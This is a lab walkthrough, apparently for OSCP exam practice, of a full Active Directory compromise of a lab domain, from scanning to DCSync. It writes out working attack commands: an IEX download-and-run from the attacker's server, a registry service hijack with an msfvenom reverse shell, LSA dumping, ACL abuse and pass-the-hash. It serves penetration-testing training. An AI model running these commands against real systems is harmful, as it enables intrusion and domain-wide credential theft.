# Chain 10: Replicant

> Follow the unseen edges, migrate into a living process, and make the controller surrender every secret.

**Tags:** Port Scanning, SMB Enumeration, AD Enumeration, Password Reuse, OSCP Exam Strategy, Kerberoasting, AS-REP Roasting, DCSync

---

## Attack Chain

### Step 1: Sweep and Scan the Subnet
*Timestamp: 0:00*

You begin with a ping sweep of the lab subnet to find live hosts, then feed those addresses into a full TCP port scan with default scripts and version detection. A ping sweep (`-sn`) sends no port probes, it only checks which hosts answer. The full scan then covers every TCP port so nothing is missed.

Rescanning later is worth it if you get stuck, because lab infrastructure can be unstable in the same way exam infrastructure sometimes is.

**Kali**
```
nmap -sn TARGET_IP/24
```

A ping sweep of the lab /24 range. `-sn` means no port scan, so it only lists which hosts are alive. Put any address in your lab range where TARGET_IP is.

```
nmap -p- -sC -sV --open -iL ips.txt -oN nmap.log
```

A full TCP scan of the live hosts listed in `ips.txt`. `-p-` scans all 65535 ports, `-sC` runs the default scripts, `-sV` gets service versions, `--open` shows only open ports and `-oN` saves the output to `nmap.log`.

> **Tip:** Save the discovered addresses to a file like `ips.txt` so you can pass the whole list to later tools with one flag.

---

### Step 2: Collect BloodHound Data and Find the DC
*Timestamp: 1:52*

While the port scan runs you collect Active Directory data with BloodHound, a tool that maps users, groups and the permissions between them into a graph. You point the collector at the domain controller as the DNS server, since Active Directory relies on DNS, and feed it the starting credentials.

Reviewing the scan you identify `DC_IP` as the domain controller from its Kerberos (88), LDAP (389) and DNS (53) ports, while the two clients have RDP and WinRM open and no RDP on the DC. Knowing each host's role tells you where to spend effort. You then load the collected data into BloodHound in the browser at `localhost:8080`.

**Kali**
```
bloodhound-python -d hackerblueprint.local -u hclarke -p Cuba-libre72 -ns DC_IP -c All
```

Collects Active Directory data as hclarke. `-d` is the domain, `-ns` is the DNS server (the DC, since Active Directory depends on DNS) and `-c All` runs every collection method. The resulting JSON files are uploaded into BloodHound.

> **Tip:** The password BloodHound shows on first login is its own web interface password, not a domain credential. Do not confuse the two.

---

### Step 3: Find a Shell by Reusing the Creds
*Timestamp: 8:07*

You reuse the starting credentials across every open protocol before trying anything harder, because credential reuse is the cheapest route to a shell. netexec reports the login as valid on SMB, WinRM and RPC, but a valid login is not the same as a shell. Only RDP gives an interactive session, because hclarke is a member of Remote Desktop Users.

You connect with xfreerdp, open PowerShell and run `whoami /all` to review hclarke's groups and privileges. Nothing there stands out, so local enumeration tools come next.

**Kali**
```
netexec smb ips.txt -u hclarke -p Cuba-libre72
```

Tests the starting credentials over SMB against every host in `ips.txt`. A `Pwn3d` tag would mean admin access; a plain valid result means the login works but gives no shell.

```
netexec winrm ips.txt -u hclarke -p Cuba-libre72
```

The same credential check over WinRM, the Windows remote management protocol. Here the login is valid but grants no session.

```
netexec rdp ips.txt -u hclarke -p Cuba-libre72
```

Checks whether the credentials allow a Remote Desktop login. This is the one protocol that gives hclarke an interactive session.

```
xfreerdp /v:TARGET_IP /u:hclarke /p:Cuba-libre72 /cert:ignore /dynamic-resolution
```

Opens an RDP session to the target. `/v` is the host, `/u` and `/p` are the credentials, `/cert:ignore` accepts the self-signed certificate and `/dynamic-resolution` lets the window resize.

**TARGET (RDP - PowerShell)**
```
whoami /all
```

Run inside the RDP session, this lists the current user's groups, privileges and security identifiers so you can spot anything that helps you escalate.

> **Tip:** A valid login and a shell are different things. netexec can show a credential as valid on SMB or WinRM while only RDP lets that user run commands.

---

### Step 4: Map the Domain in BloodHound
*Timestamp: 10:15*

With a foothold you review the graph. You mark hclarke as owned so BloodHound can draw attack paths that start from the accounts you control. The owned marker is unreliable in this version: if the skull icon does not stick, the shortest path from owned objects query returns nothing, so re-mark the account until the skull holds.

You run the usual checks: Domain Admins, Kerberoastable users (accounts whose service tickets can be cracked offline), AS-REP roastable users, DCSync rights and the Guest account. Nothing interesting turns up for hclarke beyond plain Domain Users membership, so the path forward is elsewhere.

> **Tip:** Do not trust BloodHound until the owned skull appears and stays. A missing skull silently breaks the shortest-path queries and can cost you the box.

---

### Step 5: Enumerate for Local Privesc
*Timestamp: 16:41*

Back on the host you look for a local privilege escalation. You host PowerUp, a PowerShell script that checks for common Windows misconfigurations, on a web server and pull it straight into memory with IEX, then run `Invoke-AllChecks`. It flags an unquoted service path, but you cannot write to the folder it points at, so that one is a false positive.

You then run winPEAS, a broader enumeration tool, and send its output to a file. Searching the file for entries marked severity high points you at the real finding.

**Kali**
```
python3 -m http.server 80
```

Starts a simple web server in the current folder on your Kali box so the Windows target can download tools like PowerUp over HTTP.

**TARGET (RDP - PowerShell)**
```
IEX(New-Object Net.WebClient).DownloadString('http://YOUR_IP/PowerUp.ps1'); Invoke-AllChecks
```

Downloads PowerUp into memory and runs all of its privilege checks. `IEX` executes the downloaded text without writing a file to disk, which is quieter.

```
winPEAS.exe > winpeas.log
```

Runs winPEAS, a Windows enumeration tool, and redirects its long output to `winpeas.log` so you can read and search it afterwards.

```
notepad winpeas.log
```

Opens the saved winPEAS output in Notepad over the RDP session. Search it for entries marked severity high to find the strongest findings.

> **Tip:** An unquoted service path only matters if you can write to the folder it resolves to. Check your write access before chasing it, or you waste time on a false positive.

---

### Step 6: Weak Registry ACL to SYSTEM
*Timestamp: 22:31*

The winPEAS finding is a weak permission on a service's registry key. The BUILTIN\Interactive group, which every interactively logged-in user belongs to, has full control over the `applog` service key. `sc qc applog` confirms the service auto-starts and runs as SYSTEM.

Because you can edit the key, you rewrite its `ImagePath` value (the path to the binary the service runs) to point at your own executable in `C:\Windows\Tasks\1.exe`. You build that executable with msfvenom, upload it, start a listener and reboot. On restart the service launches your payload as SYSTEM and you catch the shell.

**TARGET (RDP - PowerShell)**
```
Get-Acl -Path "HKLM:\SYSTEM\CurrentControlSet\Services\applog" | Format-List
```

Shows the access control list on the applog service's registry key. You are looking for a group you belong to, such as BUILTIN\Interactive, holding FullControl.

```
sc qc applog
```

Queries the applog service configuration. `qc` shows the start type (auto-start here) and the binary path, confirming the service runs automatically as SYSTEM.

```
reg add "HKLM\SYSTEM\CurrentControlSet\Services\applog" /v ImagePath /t REG_EXPAND_SZ /d "C:\Windows\Tasks\1.exe" /f
```

Rewrites the service's `ImagePath` so it runs your binary. `/v` names the value, `/t` sets its type, `/d` sets the new path and `/f` forces the change without a prompt.

**Kali**
```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=YOUR_IP LPORT=443 -f exe -o 1.exe
```

Builds a Windows reverse shell executable. `LHOST` is your VPN address, `LPORT` is the port it connects back on, `-f exe` sets the output format and `-o` names the file.

```
rlwrap nc -lvnp 443
```

Starts a listener for the reverse shell. `rlwrap` adds command history and line editing, which helps a lot with Windows shells; `nc -lvnp 443` listens on port 443.

**TARGET (RDP - PowerShell)**
```
shutdown /r /t 0
```

Reboots the target immediately. On restart the auto-start applog service runs your binary as SYSTEM and connects back to your listener.

> **Tip:** Use rlwrap for Windows reverse shells but not for Linux ones. On Linux the normal shell stabilisation steps fight rlwrap and break the session.

---

### Step 7: Dump and Crack Cached Creds
*Timestamp: 30:21*

As SYSTEM you add hclarke to the local Administrators group so you can dump credentials remotely with netexec, which now shows `Pwn3d` for hclarke. The SAM dump returns only local accounts, which are rarely useful across a domain.

The LSA secrets dump is the prize. It holds cached domain credentials, the logons Windows stores so a user can sign in when the domain controller is unreachable. Here it reveals a hash for a new domain user, acooper. These are MS-Cache v2 (DCC2) hashes, which cannot be passed or relayed, so you crack it with John and the rockyou.txt wordlist.

**TARGET (SYSTEM shell)**
```
net localgroup administrators hclarke /add
```

Run from the SYSTEM shell, this adds hclarke to the local Administrators group so you can authenticate remotely with admin rights and dump credentials.

**Kali**
```
netexec smb TARGET_IP -u hclarke -p Cuba-libre72 --lsa
```

Dumps LSA secrets from the host as the now-admin hclarke. `--lsa` includes cached domain logons; `--sam` would dump only the local SAM accounts.

```
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

Cracks the cached MS-Cache v2 hash saved in the file `hash` using the rockyou.txt wordlist. John detects the DCC2 format on its own.

> **Tip:** Cached domain credentials stay on a host after a reboot, so dump LSA secrets every time you reach SYSTEM, even if nobody is logged in right now.

---

### Step 8: Spray acooper and Read Its Edges
*Timestamp: 36:50*

You build a list of every domain user and spray the two passwords you now hold across all hosts and protocols, using `--continue-on-success` so netexec keeps going after the first hit. Only hclarke and acooper come back valid, so there is no wider password reuse. acooper gives no shell on WinRM or RDP, so you turn to its permissions.

You mark acooper as owned in BloodHound and find it holds outbound object control, meaning it can act on another object. The edge is a WriteOwner over a user called pmorris. This is where the chain shifts from local escalation to abusing Active Directory permissions.

**Kali**
```
netexec smb ips.txt -u users.txt -p creds.txt --continue-on-success
```

Sprays every username in `users.txt` against every password in `creds.txt` over SMB on all hosts. `--continue-on-success` stops it halting at the first valid pair so you see them all.

```
netexec winrm ips.txt -u acooper -p creds.txt
```

Checks whether acooper can get a WinRM shell on any host. Here it cannot, which pushes you toward abusing acooper's permissions instead.

> **Tip:** Re-mark each new account as owned in BloodHound. Each owned account can expose fresh outbound control edges that the graph did not show before.

---

### Step 9: Abuse WriteOwner to Reset pmorris
*Timestamp: 45:14*

BloodHound shows acooper can take ownership of pmorris. You make acooper the owner of the pmorris object with impacket-owneredit, then use that ownership to grant acooper full control over pmorris with impacket-dacledit. With full control, the cleanest move is to force a new password rather than try to crack a hash you might never recover.

You reset pmorris's password to `babygirl` and confirm the new credential works with a netexec SMB check against the domain controller. Each impacket tool needs `-dc-ip` so it can reach the controller, otherwise it fails with an invalid server status error.

**Kali**
```
impacket-owneredit -action write -new-owner acooper -target pmorris 'hackerblueprint.local/acooper:BabyGirl#1' -dc-ip DC_IP
```

Makes acooper the owner of the pmorris object. `-new-owner` is the account taking ownership, `-target` is the victim and `-dc-ip` points the tool at the domain controller. Use acooper's own cracked password here.

```
impacket-dacledit -action write -rights FullControl -principal acooper -target pmorris 'hackerblueprint.local/acooper:BabyGirl#1' -dc-ip DC_IP
```

Uses the new ownership to grant acooper full control over pmorris. `-rights FullControl` is the permission added, `-principal` is who receives it and `-target` is the object.

```
netexec smb DC_IP -u pmorris -p babygirl
```

Confirms the reset worked by authenticating as pmorris with the new password against the domain controller over SMB.

> **Tip:** WriteOwner chains into full control: take ownership, grant yourself FullControl, then force a password change. A reset gives sure access where cracking a hash does not.

---

### Step 10: Shell on Client1 and SeDebugPrivilege
*Timestamp: 53:42*

pmorris's new password opens a WinRM shell on Client1 through evil-winrm. The token holds `SeDebugPrivilege`, a privilege that lets you open and inject into any process, including ones running as SYSTEM.

You list processes and inject a reverse shell into a SYSTEM-owned process. The first attempts against processes like smss and conhost fail with error 5 (access denied), but a reliable target such as winlogon or lsass works and you land a shell as NT AUTHORITY\SYSTEM. As SYSTEM you add pmorris to the local Administrators group, dump LSA secrets again, find a cached hash for lwallis and crack it with John.

**Kali**
```
netexec winrm TARGET_IP -u pmorris -p babygirl
```

Rechecks the protocols for the new pmorris credentials and finds WinRM open on Client1, which will give a shell.

```
evil-winrm -i TARGET_IP -u pmorris -p babygirl
```

Opens an interactive WinRM shell on Client1 as pmorris. `-i` is the target host; evil-winrm is the standard client for WinRM sessions.

**CLIENT-1 (SYSTEM shell)**
```
net localgroup administrators pmorris /add
```

Run from the SYSTEM shell gained through SeDebugPrivilege, this makes pmorris a local administrator so you can dump credentials remotely.

**Kali**
```
netexec smb TARGET_IP -u pmorris -p babygirl --lsa
```

Dumps LSA secrets from Client1, revealing another cached domain credential, this time for lwallis.

```
john --wordlist=/usr/share/wordlists/rockyou.txt hash2
```

Cracks the new cached hash in `hash2` with rockyou.txt to recover lwallis's plaintext password.

> **Tip:** SeDebugPrivilege lets you inject into a SYSTEM process for a direct shell, so you avoid dumping LSASS. Pick a stable target: smss and some protected processes fail with error 5.

---

### Step 11: Clear the Remaining Checks
*Timestamp: 1:03:07*

Before the final move you clear the rest of the checklist, because thorough enumeration is what the exam rewards. You run Certipy to look for an Active Directory Certificate Services server and find none, so no certificate attacks apply.

You list and download the SMB shares across every host, including the domain controller, and find only default Group Policy `.pol` files with no stored passwords. These are dead ends, but confirming them rules out whole classes of attack and tells you the real path is the permission you already found.

**Kali**
```
certipy find -u hclarke@hackerblueprint.local -p Cuba-libre72 -dc-ip DC_IP
```

Searches for an Active Directory Certificate Services server and vulnerable templates. Here it finds no certificate authority, so certificate attacks do not apply.

```
netexec smb TARGET_IP -u pmorris -p babygirl --shares
```

Lists the SMB shares the account can see on a host and the read or write access it has to each one. Check every host, including the DC.

```
netexec smb TARGET_IP -u pmorris -p babygirl -M spider_plus -o DOWNLOAD_FLAG=True
```

Runs the spider_plus module to walk the shares and, with DOWNLOAD_FLAG set to True, downloads their files for review. Here they are only default Group Policy files.

> **Tip:** Run the share and Certipy checks for every new account you get, since read and write access differs per user. A share named something like finance or public can hint at an NTLM relay path.

---

### Step 12: WriteDacl to DCSync and Own the Domain
*Timestamp: 1:09:44*

You mark lwallis as owned and BloodHound reveals the final edge: lwallis holds WriteDacl over the domain object itself, meaning it can edit the domain's permissions. You use impacket-dacledit to grant lwallis DCSync rights, the replication permission that lets an account pull password hashes from the domain controller.

impacket-secretsdump then performs the DCSync and dumps every account's hash. You take the Administrator NTLM hash and log in with impacket-psexec using pass-the-hash, landing a SYSTEM shell on the domain controller. The whole domain falls through permissions alone.

**Kali**
```
impacket-dacledit -action write -rights DCSync -principal lwallis -target-dn 'DC=hackerblueprint,DC=local' 'hackerblueprint.local/lwallis:Frankie7!' -dc-ip DC_IP
```

Uses lwallis's WriteDacl over the domain to grant lwallis the DCSync right. `-rights DCSync` adds the replication permission and `-target-dn` is the domain object's distinguished name.

```
impacket-secretsdump 'hackerblueprint.local/lwallis:Frankie7!'@DC_IP
```

Performs a DCSync with lwallis's new rights and dumps every domain account's NTLM hash from the domain controller, including Administrator.

```
impacket-psexec 'hackerblueprint.local/administrator'@DC_IP -hashes :NTLM_HASH
```

Logs in as Administrator using pass-the-hash. `-hashes :NTLM_HASH` supplies the NTLM hash in place of a password, with the LM half left empty, giving a SYSTEM shell on the DC.

> **Tip:** WriteDacl over the domain object is game over: grant yourself DCSync, dump every hash, then pass-the-hash as Administrator onto the domain controller.

---

## Key Techniques Used
- Port scanning and network reconnaissance (nmap)
- BloodHound AD graph enumeration
- Credential reuse testing across protocols (SMB, WinRM, RDP)
- Weak registry ACL abuse (service ImagePath hijack)
- Reverse shell via msfvenom payload
- LSA secrets dump and cached credential extraction (DCC2)
- Password cracking with John the Ripper
- WriteOwner → FullControl → ForceChangePassword ACL chain
- SeDebugPrivilege process injection for SYSTEM
- ADCS enumeration (ruling out certificate attacks)
- Share spidering for credential hunting
- WriteDacl → DCSync privilege escalation
- Pass-the-hash with impacket-psexec

## Credentials Collected

| Account | Password/Hash | Source |
|---------|--------------|--------|
| hclarke | Cuba-libre72 | Starting credentials |
| acooper | BabyGirl#1 | LSA cached credential (DCC2 cracked) |
| pmorris | babygirl | Forced password reset via WriteOwner chain |
| lwallis | Frankie7! | LSA cached credential (DCC2 cracked) |
| Administrator | NTLM_HASH | DCSync via WriteDacl |
